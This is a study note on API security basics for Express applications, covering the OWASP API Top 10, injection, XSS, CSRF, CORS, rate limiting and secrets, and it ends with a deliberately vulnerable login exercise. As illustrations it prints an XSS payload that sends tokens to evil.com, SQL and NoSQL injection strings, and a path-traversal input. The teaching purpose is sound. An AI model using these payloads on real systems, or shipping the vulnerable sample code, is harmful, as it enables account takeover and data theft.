# Day 17: API Security Basics

![Day 17 cheat sheet](sketches/17-security-basics.svg)

## 1. OWASP API Security Top 10 (2023)

| # | Name | Plain meaning | Fix |
|---|---|---|---|
| API1 | Broken Object Level Authorization (**BOLA**) | change `/orders/5` to `/orders/6` and see someone else's order | check **ownership** on every object |
| API2 | Broken Authentication | weak login, no rate limit, tokens never expire | bcrypt, rate limit, short tokens |
| API3 | Broken Object **Property** Level Authorization | API returns `passwordHash`, or accepts `isAdmin: true` in body | whitelist output fields, Zod strips input |
| API4 | Unrestricted Resource Consumption | no limits: huge pages, giant uploads, unlimited requests | rate limit, max `limit`, body size limits |
| API5 | Broken **Function** Level Authorization | member can call `DELETE /admin/users/3` | `requireRole` on admin routes |
| API6 | Unrestricted Access to Sensitive Business Flows | bots buy all tickets, spam signups | captcha, per-user limits |
| API7 | Server-Side Request Forgery (**SSRF**) | "fetch this URL" feature used to hit `http://169.254.169.254` (cloud metadata) | allowlist hosts, block private IPs |
| API8 | Security Misconfiguration | stack traces in errors, CORS `*` with cookies, debug on | helmet, generic 500s, strict CORS |
| API9 | Improper Inventory Management | old `/api/v0` still live and unpatched | track and retire old versions |
| API10 | Unsafe Consumption of APIs | trusting third-party API data blindly | validate external responses too |

## 2. Injection

### NoSQL injection (Mongo)

```js
// login body: { "email": "admin@x.com", "password": { "$ne": null } }
const user = await User.findOne({ email: req.body.email, password: req.body.password });
// password: { $ne: null } matches ANY password -> logged in as admin!
```

Fixes:
- **Validate types** with Zod (`password: z.string()` rejects objects).
- Never compare passwords in the query; use `bcrypt.compare`.
- Mongoose's `sanitizeFilter: true` option, or strip keys starting with `$`.

### SQL injection

```js
// BAD: string building
await db.query(`SELECT * FROM users WHERE email = '${email}'`);
// email = "' OR '1'='1" -> returns every user
// email = "'; DROP TABLE users; --" -> bye bye

// GOOD: parameterized query (values sent separately, never parsed as SQL)
await db.query("SELECT * FROM users WHERE email = $1", [email]);
```

Prisma/Mongoose queries are parameterized for you. Danger: `prisma.$queryRawUnsafe(...)` with string concatenation. Use the tagged template `prisma.$queryRaw\`... ${email}\``, which is safe.

## 3. XSS (Cross-Site Scripting)

Attacker stores `<script>fetch('https://evil.com?c='+localStorage.token)</script>` as a note text. Another user's browser renders it and runs it.

- React escapes text by default; danger zones: `dangerouslySetInnerHTML`, `innerHTML`, `href="javascript:..."`.
- Server: validate input, **escape output** in server-rendered HTML, sanitize allowed HTML with **DOMPurify**/`sanitize-html`.
- **Content-Security-Policy** header (helmet sets one) blocks inline scripts.
- **httpOnly cookies** so XSS can't read tokens.

## 4. CSRF (Cross-Site Request Forgery)

You're logged into `bank.com` (cookie). You visit `evil.com`, which auto-submits a form to `bank.com/transfer`. The browser **attaches your cookie**, so the bank thinks it's you.

Only a problem when auth is in **cookies** (sent automatically). `Authorization: Bearer` headers aren't sent automatically.

Fixes:
- **`SameSite=Lax` or `Strict`** cookies (browser won't send them on cross-site POSTs).
- CSRF tokens (double-submit token) for older setups.
- Never change state with `GET`.

## 5. Rate limiting

```
npm i express-rate-limit
```

```js
const { rateLimit } = require("express-rate-limit");

const apiLimiter = rateLimit({
    windowMs: 15 * 60 * 1000, // 15 minutes
    limit: 100,               // 100 requests per IP per window
    standardHeaders: "draft-8",
    legacyHeaders: false,
});

const loginLimiter = rateLimit({ windowMs: 15 * 60 * 1000, limit: 5 }); // brute force

app.use("/api", apiLimiter);
app.use("/api/v1/auth/login", loginLimiter);
```

- Returns **429 Too Many Requests**.
- Default store is **in memory**: with several server instances, use a **Redis store** so limits are shared.
- Behind a proxy (Render, Nginx, load balancer) set `app.set("trust proxy", 1)` so `req.ip` is the real client IP.

## 6. helmet

```js
const helmet = require("helmet");
app.use(helmet());
```

Sets safe HTTP headers: `Content-Security-Policy`, `Strict-Transport-Security` (HTTPS only), `X-Content-Type-Options: nosniff`, `X-Frame-Options` (no clickjacking), removes `X-Powered-By: Express`.

## 7. Correct CORS

```js
const cors = require("cors");

const allowed = (process.env.CORS_ORIGINS ?? "").split(","); // "https://app.com,http://localhost:5173"

app.use(cors({
    origin(origin, cb) {
        if (!origin || allowed.includes(origin)) return cb(null, true); // no origin = curl / server-to-server
        cb(new Error("Not allowed by CORS"));
    },
    credentials: true, // allow cookies
}));
```

- **Never** `origin: "*"` together with `credentials: true` (browsers block it anyway, and reflecting any origin is a hole).
- CORS protects **users' browsers**, not your API. Server-side auth is still required.

## 8. Config with dotenv + validation

```
# .env   (NOT committed)
NODE_ENV=development
PORT=3000
DATABASE_URL=postgres://user:pass@localhost:5432/tasks
JWT_SECRET=change-me-to-64-random-chars-xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
CORS_ORIGINS=http://localhost:5173
```

```
# .env.example  (committed, no real values)
NODE_ENV=
PORT=
DATABASE_URL=
JWT_SECRET=
CORS_ORIGINS=
```

```js
// config/env.js  (load once, validate, export; crash early if wrong)
require("dotenv").config(); // or: node --env-file=.env server.js (Node 20.6+)
const { z } = require("zod");

const schema = z.object({
    NODE_ENV: z.enum(["development", "test", "production"]).default("development"),
    PORT: z.coerce.number().default(3000),
    DATABASE_URL: z.url(),
    JWT_SECRET: z.string().min(32, "JWT_SECRET must be at least 32 chars"),
    CORS_ORIGINS: z.string().default(""),
});

const parsed = schema.safeParse(process.env);
if (!parsed.success) {
    console.error("Invalid environment:", parsed.error.issues);
    process.exit(1);
}
module.exports = parsed.data; // typed, numbers are numbers
```

Rest of the app uses `config.PORT`, never `process.env.PORT` directly.

## 9. Secrets handling

- `.env` in `.gitignore`. Commit `.env.example` only.
- A secret pushed to Git is **compromised forever** (history). **Rotate** it, don't just delete the commit.
- Production secrets live in the platform's **environment settings** or a secret manager (AWS Secrets Manager, Doppler, Vault).
- Don't log secrets, tokens or passwords (pino has `redact` for this).
- Different secrets per environment.

## 10. npm audit and dependencies

```
npm audit              # list known vulnerabilities in your dependency tree
npm audit fix          # apply compatible fixes
npm outdated           # see what's behind
```

Also: keep the lockfile committed, use `npm ci`, enable Dependabot/Renovate, be careful with tiny unknown packages (supply-chain attacks, typosquatting like `expresss`).

## 11. Other quick wins

- `express.json({ limit: "100kb" })` to stop giant bodies.
- Hide stack traces in production errors.
- Use HTTPS everywhere (the platform usually does this).
- Avoid `eval`, `new Function`, and `child_process.exec` with user input (command injection). Use `execFile` with an args array.
- Validate file uploads: size, MIME type, and never trust the original file name (path traversal: `../../etc/passwd`).

## Practice: spot 5 vulnerabilities

```js
app.use(cors({ origin: "*", credentials: true }));                         // 1
app.post("/login", async (req, res) => {
    const user = await User.findOne({ email: req.body.email, password: req.body.password }); // 2, 3
    if (!user) return res.status(401).send("Wrong password for " + req.body.email);          // 4
    res.json({ token: jwt.sign({ id: user.id, password: user.password }, "secret123") });    // 5, 6
});
app.get("/orders/:id", auth, async (req, res) => res.json(await Order.findById(req.params.id))); // 7
```

<details><summary>Answers</summary>

1. CORS `*` with credentials: misconfiguration. Use an allowlist.
2. Plain-text password stored and compared in the DB: use bcrypt.
3. NoSQL injection: `password: { "$ne": null }` logs in. Validate types with Zod.
4. User enumeration ("wrong password for X" tells attackers the email exists). Use one generic message. Also no rate limit on login.
5. Password inside the JWT payload (anyone can decode it).
6. Hard-coded weak secret, no expiry. Use a long secret from env and `expiresIn`.
7. BOLA: any logged-in user can read any order. Check `order.userId === req.user.id`.
</details>

## Interview lines

- "The top API risk is **BOLA**: always check the user owns the object, not just that they're logged in."
- "I prevent **SQL injection** with parameterized queries or an ORM, and **NoSQL injection** by validating types so objects like `{ $ne: null }` are rejected."
- "**XSS** is prevented by escaping output, CSP and httpOnly cookies; **CSRF** only matters with cookie auth and is handled with **SameSite** cookies or CSRF tokens."
- "I add **rate limiting** (stricter on login), **helmet** for headers, an **allowlist CORS** config, and body size limits."
- "Config is loaded from env, **validated at startup** with Zod, and the app crashes early if it's wrong. Secrets never go in Git; a leaked secret gets rotated."
- "I run **`npm audit`** and use Dependabot to keep dependencies patched."
